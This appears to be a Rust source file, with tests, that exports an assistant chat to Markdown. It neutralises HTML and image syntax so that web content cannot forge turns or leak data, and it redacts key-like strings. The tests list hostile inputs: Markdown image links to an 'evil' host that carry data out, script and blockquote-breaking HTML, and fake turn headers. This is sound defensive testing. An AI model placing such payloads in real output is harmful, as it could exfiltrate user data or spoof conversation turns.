//! "Export Markdown": the present chat as one file, with the questions, the answers and a line for each step.
//!
//! An answer can hold text from the web. It must not look like another turn, so every question and answer is a quote: what
//! it opens ends with it, and its headings stay inside.

use super::html::limit_nesting;
use crate::footprint;
use crate::memory::secrets::redact;
use crate::sanitize::clean;
use crate::turn::UNFINISHED;
use crate::ui::app::{App, Block, RESULT};
use pulldown_cmark::{Event, Options, Parser, Tag};

/// Characters of a step's line.
const STEP_MAX: usize = 200;

#[derive(Debug, Default)]
pub struct Export {
    pub text: String,
    pub questions: usize,
    /// Lines that were taken out because they looked like a password or key.
    pub hidden: usize,
}

/// The finished turns of this chat. None: there are none. The caller has checked the mode.
pub fn export(app: &App) -> Option<Export> {
    let (older, blocks) = app.finished_turns();
    let mut e = Export { text: "# Chat with Qwen\n\n".into(), ..Default::default() };
    if app.has_summary() {
        e.text.push_str("*The older part of this chat is now a summary, which is not in this file. Below are the questions and answers that kestrel still has.*\n\n");
    }
    if app.left_out() > 0 {
        e.text.push_str(&format!("*The oldest turns ({}) are not in this file: they were left out when the chat was opened again.*\n\n", app.left_out()));
    }
    for t in older {
        // a round of a goal goes on under the question before it
        if t.user == crate::goal::GO_ON && e.questions > 0 {
            e.answer(&t.assistant);
            continue;
        }
        e.question(crate::attach::typed(&t.user));
        if !e.answer(&t.assistant) {
            e.text.push_str("(No answer.)\n\n");
        }
    }
    for turn in blocks.chunk_by(|_, b| !matches!(b, Block::User(_))) {
        let mut answered = false;
        for (i, b) in turn.iter().enumerate() {
            match b {
                // not of this chat, and not from Qwen in it
                Block::Answer(_) if i > 0 && matches!(&turn[i - 1], Block::Meta(t) if t.starts_with(RESULT) || t.starts_with(footprint::RESULT)) => {}
                Block::User(t) => e.question(t),
                Block::Answer(t) => answered |= e.answer(t),
                Block::Activity(t) => e.step(t),
                Block::Error(t) if t == "Stopped." => {
                    e.gap();
                    e.text.push_str("(Stopped.)\n\n");
                    answered = true;
                }
                _ => {}
            }
        }
        e.gap();
        if !answered {
            e.text.push_str("(No answer.)\n\n");
        }
    }
    e.text.truncate(e.text.trim_end().len());
    e.text.push('\n');
    (e.questions > 0).then_some(e)
}

impl Export {
    /// After the list of the steps.
    fn gap(&mut self) {
        if !self.text.ends_with("\n\n") {
            self.text.push('\n');
        }
    }

    fn redacted(&mut self, t: &str) -> String {
        let (t, n) = redact(&clean(t));
        self.hidden += n;
        t
    }

    fn quote(&mut self, t: &str) {
        self.gap();
        // some programs end a line at these two as well
        let t = self.redacted(&t.replace(['\u{2028}', '\u{2029}'], "\n"));
        let t = t.trim_end().trim_start_matches('\n');
        let quoted: String = t.lines().map(|l| if l.is_empty() { ">\n".into() } else { format!("> {}\n", l) }).collect();
        self.text.push_str(&harmless(&quoted));
        self.text.push('\n');
    }

    fn question(&mut self, t: &str) {
        self.questions += 1;
        self.text.push_str("## You\n\n");
        self.quote(t);
        self.text.push_str("## Qwen\n\n");
    }

    /// False: it is none, only kestrel's note for Qwen about a turn that was stopped.
    fn answer(&mut self, t: &str) -> bool {
        let is = !t.trim().is_empty() && !t.starts_with(UNFINISHED);
        if is {
            self.quote(t);
        }
        is
    }

    /// The line that the page shows, as code.
    fn step(&mut self, t: &str) {
        let line = t.replace(['\n', '\u{2028}', '\u{2029}'], " ");
        let line = line.trim();
        let (line, failed) = line.strip_suffix('✗').map_or((line, ""), |l| (l.trim_end(), " (failed)"));
        // before it is cut: half a key would not be noticed as one
        let line = self.redacted(line);
        let mut short: String = line.chars().take(STEP_MAX).collect();
        if short.len() < line.len() {
            short.push('…');
        }
        let fence = "`".repeat(short.split(|c| c != '`').map(str::len).max().unwrap_or(0) + 1);
        let space = if fence.len() > 1 { " " } else { "" };
        self.text.push_str(&format!("- {}{}{}{}{}{}\n", fence, space, short, space, fence, failed));
    }
}

/// Without HTML, which could end the quote or hide what follows, and without pictures, which a viewer would fetch from the
/// internet by itself. Both stay readable as text; code stays as it is.
fn harmless(md: &str) -> String {
    let mut md = limit_nesting(md).into_owned();
    // what was inside HTML is Markdown afterwards, and can hold a picture
    for _ in 0..4 {
        let (mut cuts, mut code) = (Vec::new(), Vec::new());
        for (event, at) in Parser::new_ext(&md, Options::ENABLE_TABLES | Options::ENABLE_STRIKETHROUGH | Options::ENABLE_TASKLISTS | Options::ENABLE_FOOTNOTES).into_offset_iter() {
            match event {
                Event::Html(_) | Event::InlineHtml(_) => cuts.extend(md[at.clone()].match_indices('<').map(|(i, _)| at.start + i)),
                Event::Code(_) | Event::Start(Tag::CodeBlock(_)) => code.push(at),
                _ => {}
            }
        }
        // also one that is no picture yet: its address can stand in another answer
        cuts.extend(md.match_indices("![").map(|(i, _)| i).filter(|i| !escaped_at(&md, *i) && !code.iter().any(|c| c.contains(i))));
        if cuts.is_empty() {
            return md;
        }
        cuts.sort_unstable();
        cuts.dedup();
        md = escaped(&md, cuts);
    }
    // made to be difficult: then code shows the backslashes, too
    let all = md.match_indices(['<', '!']).map(|(i, _)| i).collect();
    escaped(&md, all)
}

/// Is there a backslash for this place? An even number of them is plain text.
fn escaped_at(md: &str, at: usize) -> bool {
    md.as_bytes()[..at].iter().rev().take_while(|b| **b == b'\\').count() % 2 == 1
}

/// With a backslash at these places, unless one is there.
fn escaped(md: &str, places: Vec<usize>) -> String {
    let mut out = String::with_capacity(md.len() + places.len());
    let mut from = 0;
    for at in places {
        out.push_str(&md[from..at]);
        if !escaped_at(&out, out.len()) {
            out.push('\\');
        }
        from = at;
    }
    out + &md[from..]
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::compact::MARK;
    use crate::harness::{RouteDecision, Turn};
    use crate::turn::{Config, StageState, TurnEvent};
    use pulldown_cmark::TagEnd;

    fn page() -> App {
        App::for_tests(Config { chat: true, ..Default::default() }).for_page()
    }
    fn finish(a: &mut App, answer: &str) {
        let route = RouteDecision { route: "chat".into(), profile: "plain".into(), query: String::new(), needs_research: "none".into(), reason: String::new() };
        a.apply(TurnEvent::Finished { route, answer: answer.into() });
    }
    fn ask(a: &mut App, q: &str, answer: &str) {
        a.start_turn(q);
        finish(a, answer);
    }
    /// The headings that are in no quote. Fails if a viewer would get HTML or a picture.
    fn headings(md: &str) -> Vec<String> {
        let (mut quotes, mut open, mut out) = (0, false, Vec::new());
        for e in Parser::new_ext(md, Options::all()) {
            match e {
                Event::Html(t) | Event::InlineHtml(t) => panic!("HTML: {}", t),
                Event::Start(Tag::Image { dest_url, .. }) => panic!("a picture: {}", dest_url),
                Event::Start(Tag::BlockQuote(_)) => quotes += 1,
                Event::End(TagEnd::BlockQuote(_)) => quotes -= 1,
                Event::Start(Tag::Heading { .. }) if quotes == 0 => (open, _) = (true, out.push(String::new())),
                Event::End(TagEnd::Heading(_)) => open = false,
                Event::Text(t) if open => out.last_mut().unwrap().push_str(&t),
                _ => {}
            }
        }
        out
    }

    #[test]
    fn a_chat_becomes_a_file() {
        let mut a = page();
        assert!(export(&a).is_none());
        a.meta("PRIVATE note");
        assert!(export(&a).is_none());
        a.start_turn("why\nred?");
        a.apply(TurnEvent::Attached("why\nred? PRIVATE file".into()));
        a.apply(TurnEvent::Stage { id: "answer", label: "PRIVATE stage".into(), state: StageState::Running });
        a.apply(TurnEvent::Thinking("PRIVATE thought".into()));
        a.apply(TurnEvent::Token("I look.".into()));
        a.apply(TurnEvent::Diff("+PRIVATE".into()));
        a.apply(TurnEvent::Activity("$ ls `x`\n## You".into()));
        a.apply(TurnEvent::Activity("$ false ✗".into()));
        a.apply(TurnEvent::Token("Because:\n\n```c\nint a;\n```".into()));
        finish(&mut a, "Because");
        a.start_turn("two");
        a.apply(TurnEvent::Error("stopped".into()));
        a.start_turn("three");
        a.apply(TurnEvent::Error("PRIVATE error".into()));
        let e = export(&a).unwrap();
        assert_eq!(
            e.text,
            "# Chat with Qwen\n\n## You\n\n> why\n> red?\n\n## Qwen\n\n> I look.\n\n- `` $ ls `x` ## You ``\n- `$ false` (failed)\n\n> Because:\n>\n> ```c\n> int a;\n> ```\n\n\
             ## You\n\n> two\n\n## Qwen\n\n(Stopped.)\n\n## You\n\n> three\n\n## Qwen\n\n(No answer.)\n"
        );
        assert_eq!((e.questions, e.hidden), (3, 0));
    }

    #[test]
    fn an_answer_cannot_look_like_another_turn() {
        for bad in [
            "```\nopen", "~~~~\n## You", "## You\n\nrm it", "You\n===", "> ## You", "a\r## You\r\n## You", "a\u{2028}## You\u{2029}# You", "1. x\n\n   ```", "\n\n## You", "    ## You",
            "<!-- hidden", "</blockquote>\n<h2>You</h2>", "x </blockquote><h2>You</h2>", "<script>", "<textarea>\n\n", "<div>\n![x](http://evil/?d=1)\n</div>", "\t<script>", "- a\n\t<style>",
            "![x](http://evil/?d=1)", "![x][r]\n\n[r]: http://evil/", "\\\\![x](http://evil/)", "[![x](http://evil/)](http://b/)", "<b\n>", "<![CDATA[", "<?x", "| a |\n|---|\n| <i> ![](http://evil/) |",
            &">".repeat(500), &"<a>![".repeat(300),
        ] {
            let mut a = page();
            ask(&mut a, bad, bad);
            ask(&mut a, "next", "good");
            let t = export(&a).unwrap().text;
            assert_eq!(headings(&t), ["Chat with Qwen", "You", "Qwen", "You", "Qwen"], "{:?}: {}", bad, t);
            assert!(t.lines().all(|l| l.is_empty() || l.starts_with('>') || ["# Chat with Qwen", "## You", "## Qwen"].contains(&l)), "{:?}: {}", bad, t);
            assert!(t.ends_with("> next\n\n## Qwen\n\n> good\n"), "{}", t);
        }
        // code stays as it is, and so do links
        let code = "```html\n<b>![x](y)</b>\n```\n`<i>` and <https://a.org> [b](http://b.org)\n1 < 2";
        let mut a = page();
        ask(&mut a, "q", code);
        assert!(export(&a).unwrap().text.ends_with(&format!("{}\n", code.lines().map(|l| format!("> {}", l)).collect::<Vec<_>>().join("\n"))));
    }

    #[test]
    fn answers_cannot_make_a_picture_together() {
        for (one, two) in [("![x][r]", "[r]: http://evil/?d=1"), ("[r]: http://evil/?d=1", "a ![r] b"), ("![r][]", "[r]: http://evil/")] {
            let mut a = page();
            ask(&mut a, "q", one);
            ask(&mut a, "q", two);
            assert_eq!(headings(&export(&a).unwrap().text).len(), 5);
        }
    }

    #[test]
    fn the_result_of_a_task_is_not_qwens_answer() {
        let mut a = page();
        ask(&mut a, "one", "x");
        a.meta(format!("{} (news). Qwen does not see it", RESULT));
        a.blocks.push(Block::Answer("WEB".into()));
        ask(&mut a, "two", "y");
        let t = export(&a).unwrap().text;
        assert!(!t.contains("WEB") && t.contains("> x") && t.contains("> y"), "{}", t);
    }

    #[test]
    fn what_looks_like_a_key_is_left_out_everywhere() {
        let mut a = page();
        a.start_turn("my password is hunter2\nset up wifi");
        a.apply(TurnEvent::Activity(format!("$ echo {} ghp_abcdefghij0123456789", "x".repeat(STEP_MAX - 14))));
        a.apply(TurnEvent::Activity(format!("$ echo {}", "é".repeat(STEP_MAX))));
        finish(&mut a, "```\n-----BEGIN PRIVATE KEY-----\nabcd/efgh\n-----END PRIVATE KEY-----\n```\nfine");
        let e = export(&a).unwrap();
        for s in ["hunter2", "ghp_", "abcd"] {
            assert!(!e.text.contains(s), "{}: {}", s, e.text);
        }
        assert!(e.hidden == 5 && e.text.contains("> set up wifi") && e.text.contains("> fine") && e.text.contains("é…`\n"), "{} {}", e.hidden, e.text);
    }

    #[test]
    fn a_running_turn_is_not_in_the_file() {
        let mut a = page();
        a.start_turn("one");
        a.apply(TurnEvent::Token("half".into()));
        assert!(export(&a).is_none());
        for steps in [0, 1, 400] {
            let mut a = page();
            ask(&mut a, "one", "x");
            a.start_turn("two");
            (0..steps).for_each(|i| a.apply(TurnEvent::Activity(format!("RUNNING {}", i))));
            let t = export(&a).unwrap().text;
            assert!(t.contains("> one") && !t.contains("two") && !t.contains("RUNNING"), "{}", t);
        }
    }

    #[test]
    fn a_long_chat_is_whole_and_a_summary_is_named() {
        let mut a = page();
        for i in 0..200 {
            ask(&mut a, &format!("q{}.", i), &format!("a{}.", i));
        }
        assert!(!a.blocks.iter().any(|b| matches!(b, Block::User(t) if t == "q0.")), "the page has only the end");
        let e = export(&a).unwrap();
        assert_eq!(e.questions, 200);
        for i in 0..200 {
            assert_eq!(e.text.matches(&format!("> q{}.\n\n## Qwen\n\n> a{}.\n", i, i)).count(), 1);
        }
        assert!(!e.text.contains("summary"));
        // the page still has these questions
        let mut a = page();
        for i in 0..4 {
            ask(&mut a, &format!("q{}.", i), "a");
        }
        a.apply(TurnEvent::Compacted { turns: 2, summary: "PRIVATE".into() });
        let e = export(&a).unwrap();
        assert!(e.questions == 4 && e.text.matches("is now a summary").count() == 1 && !e.text.contains("PRIVATE") && !e.text.contains(MARK), "{}", e.text);
        // and here it has none of them any more
        (0..300).for_each(|_| a.meta("x"));
        let e = export(&a).unwrap();
        assert!(e.questions == 2 && e.text.contains("> q2.") && e.text.contains("is now a summary") && !e.text.contains("PRIVATE"), "{}", e.text);
    }

    #[test]
    fn a_resumed_chat_says_what_is_missing() {
        let d = std::env::temp_dir().join(format!("kestrel-export-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        let mut m = crate::memory::Memory::open(d.clone());
        for i in 0..5 {
            m.save_turn(&format!("q{}", i), &"word ".repeat(16_000), &[]).unwrap();
        }
        m.save_turn("last", &format!("{}; it failed.)", UNFINISHED), &[]).unwrap();
        m.new_chat();
        let mut a = App::for_tests(Config { chat: true, memory: Some(m), ..Default::default() }).for_page();
        let name = a.cfg.memory.as_ref().unwrap().newest_chats(1)[0].name.clone();
        a.open_chat(&name).unwrap();
        let e = export(&a).unwrap();
        assert!(e.text.contains(&format!("The oldest turns ({}) are not", 6 - e.questions)) && e.questions < 6, "{:.300}", e.text);
        assert!(e.text.ends_with("> last\n\n## Qwen\n\n(No answer.)\n"));
        a.send_line("/clear").unwrap();
        ask(&mut a, "new", "x");
        assert!(!export(&a).unwrap().text.contains("oldest"));
        std::fs::remove_dir_all(d).unwrap();
    }

    #[test]
    fn text_of_the_vm_above_is_not_of_this_chat() {
        let mut a = App::for_tests(Config::default()).for_page();
        ask(&mut a, "dark question", "dark answer");
        a.send_line("/mode chat").unwrap();
        assert!(export(&a).is_none() && a.blocks.iter().any(|b| matches!(b, Block::User(_))));
        a.history.push(Turn { user: "scrolled away".into(), assistant: "x".into() });
        ask(&mut a, "bright", "x");
        let t = export(&a).unwrap().text;
        assert!(t.contains("> scrolled away") && t.contains("> bright") && !t.contains("dark"), "{}", t);
    }
}
